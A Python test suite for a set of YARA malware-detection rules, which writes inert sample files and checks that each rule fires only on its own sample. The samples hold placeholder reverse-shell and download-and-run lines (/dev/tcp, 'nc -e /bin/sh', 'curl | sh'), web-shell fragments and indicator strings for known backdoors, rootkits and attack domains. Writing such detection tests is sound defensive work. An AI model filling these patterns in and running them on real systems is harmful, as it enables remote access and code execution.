"""Bundled YARA rules: they compile without warnings, each rule hits its sample and nothing else.

Samples are built here from inert text: names, placeholder words and comments. The script samples hold
no address or port, sit in comment lines, and are never executed."""
import os
import re
import shutil
import struct
import subprocess
import unittest

import fakefw
import helpers as H

YARA = shutil.which("yara")
ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 9 + struct.pack("<H", 2) + b"\0" * 46
SO = ELF[:16] + struct.pack("<H", 3) + ELF[18:]
CLASS = b"\xca\xfe\xba\xbe\x00\x00\x00\x34"
SH = b"#!/bin/sh\n"

POSITIVE = {
    "goat.so": (SO + b"/tmp/.sshd.ipc\0", "XFA_CRIT_PygmyGoat"),
    "asnarok.sh": (b"# sophosfirewallupdate.com .post_MI cssconf.bin\n", "XFA_CRIT_Asnarok_Script"),
    "covert": (ELF + b"8CResoule\0", "XFA_CRIT_CovertChannels_Backdoor"),
    "snoopy": (ELF + b"snd_floppy\0", "XFA_CRIT_CloudSnooper"),
    "behinder.jsp": (b"placeholder text: e45e329feb5d925b javax.crypto.Cipher\n", "XFA_HIGH_Behinder"),
    "filter.class": (CLASS + b"javax/servlet/Filter\0defineClass\0java/util/Base64\0", "XFA_HIGH_Java_Filter_Loader"),
    "cmd.jsp": (b"<%-- placeholder: getParameter( and Runtime.getRuntime().exec( --%>\n", "XFA_HIGH_JSP_Command_Shell"),
    "cmd.php": (b"<? /* placeholder: eval($_POST) */ ?>\n", "XFA_HIGH_PHP_Web_Shell"),
    "devtcp.sh": (SH + b"# exec 5<>/dev/tcp/HOST/PORT\n", "XFA_HIGH_Shell_Backdoor_Script"),
    "shi.sh": (SH + b"# sh -i PLACEHOLDER /dev/tcp/HOST/PORT\n", "XFA_HIGH_Shell_Backdoor_Script"),
    "fifo.sh": (SH + b"# mkfifo PLACEHOLDER; nc PLACEHOLDER\n", "XFA_HIGH_Shell_Backdoor_Script"),
    "nce.sh": (SH + b"# nc PLACEHOLDER -e /bin/sh\n", "XFA_HIGH_Shell_Backdoor_Script"),
    "socket.py": (b"#!/usr/bin/python\n# socket.socket( PLACEHOLDER dup2\n", "XFA_HIGH_Shell_Backdoor_Script"),
    "drop.sh": (SH + b"# curl PLACEHOLDER -o /tmp/x\n# chmod +x /tmp/x\n", "XFA_MED_Download_And_Run_Script"),
    "pipe.sh": (SH + b"# curl -s http://PLACEHOLDER | sh\n", "XFA_HIGH_Download_Pipe_Shell"),
    "frpc": (ELF + b"github.com/fatedier/frp/client\0", "XFA_HIGH_Tunnel_Tool"),
    "sliver": (ELF + b"sliverpb.Register\0", "XFA_CRIT_C2_Framework"),
    "mettle": (ELF + b"stdapi_fs_ls\0core_loadlib\0", "XFA_CRIT_C2_Framework"),
    "miner": (ELF + b"stratum+tcp://\0randomx\0", "XFA_HIGH_Coin_Miner"),
    "hide.so": (SO + b"dlsym\0bdvl\0", "XFA_HIGH_Preload_Rootkit"),
    "hide2.so": (SO + b"dlsym\0/etc/ld.so.preload\0/proc/net/tcp\0readdir64\0/proc/self/fd/%d\0", "XFA_HIGH_Preload_Rootkit"),
    "kit.ko": (ELF + b"vermagic=5.15\0diamorphine\0", "XFA_HIGH_Kernel_Rootkit"),
    "packed": (ELF + b"\0" * 100 + b"UPX!", "XFA_LOW_Packed_Program"),
}
NEGATIVE = {
    "blocklist.txt": b"sophosfirewallupdate.com\nragnarokfromasgard.com\nfiledownloaderserver.com\n",
    "names.txt": b"/tmp/.sshd.ipc snd_floppy CResoule diamorphine github.com/fatedier/frp stratum+tcp:// xmrig\n",
    "signature.bin": b"\x01\x02e45e329feb5d925b javax.crypto.Cipher\x00",
    "servlet.class": CLASS + b"javax/servlet/Filter\0doFilter\0java/util/Base64\0",
    "fat.macho": b"\xca\xfe\xba\xbe\x00\x00\x00\x02" + b"javax/servlet/Filter\0defineClass\0java/util/Base64\0",
    "page.jsp": b"<%-- getParameter( --%> plain page\n",
    "admin.php": b"<? $x = $_POST['name']; system('uptime'); ?>\n",
    "check.sh": SH + b"nc -z 192.0.2.1 443\nsh -i\nmkfifo /run/queue\ncurl -s http://192.0.2.1/x -o /var/x\necho x | sh\n",
    "module.ko": ELF + b"vermagic=5.15\0sys_call_table\0",
    "trace.so": SO + b"dlsym\0readdir64\0",
    "late": ELF + b"\0" * 4000 + b"UPX!",
}


class RuleTextTests(unittest.TestCase):
    def test_every_rule_is_documented_and_has_a_sample(self):
        with open(H.RULES, encoding="utf-8") as fh:
            text = fh.read()
        rules = dict(re.findall(r"^rule (\w+)\s*\{(.*?)^\}", text, re.M | re.S))
        self.assertEqual(set(rules), {r for _, r in POSITIVE.values()})
        for name, body in rules.items():
            self.assertRegex(name, r"^XFA_(CRIT|HIGH|MED|LOW)_")
            for key in ("description", "attack", "fp"):
                self.assertRegex(body, r'%s = "[^"]+"' % key, name)


@unittest.skipUnless(YARA, "yara is not installed")
class YaraRuleTests(H.TempCase):
    def scan(self, *folders):
        out = {}
        for folder in folders:
            p = subprocess.run([YARA, "-w", "-r", H.RULES, folder], stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
            self.assertEqual((p.returncode, p.stderr), (0, ""))
            for line in p.stdout.splitlines():
                rule, path = line.split(" ", 1)
                out.setdefault(os.path.basename(path), set()).add(rule)
        return out

    def test_no_warnings(self):
        p = subprocess.run([YARA, "--fail-on-warnings", H.RULES, os.devnull], stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
        self.assertEqual((p.returncode, p.stdout, p.stderr), (0, "", ""))

    def test_samples(self):
        folder = os.path.join(self.tmp, "samples")
        os.makedirs(folder)
        for name, data in list({k: v[0] for k, v in POSITIVE.items()}.items()) + list(NEGATIVE.items()):
            with open(os.path.join(folder, name), "wb") as fh:
                fh.write(data)
        self.assertEqual(self.scan(folder), {k: {v[1]} for k, v in POSITIVE.items()})

    def test_quiet_on_this_machines_programs(self):
        self.assertEqual({k: v for k, v in self.scan(*[d for d in ("/bin/", "/etc/init.d", "/lib/systemd") if os.path.isdir(d)]).items()
                          if v != {"XFA_LOW_Packed_Program"}}, {})

    def test_quiet_on_the_normal_firewall(self):
        self.assertEqual(self.scan(fakefw.build(os.path.join(self.tmp, "fw")).root) if shutil.which("busybox") else {}, {})


if __name__ == "__main__":
    unittest.main()
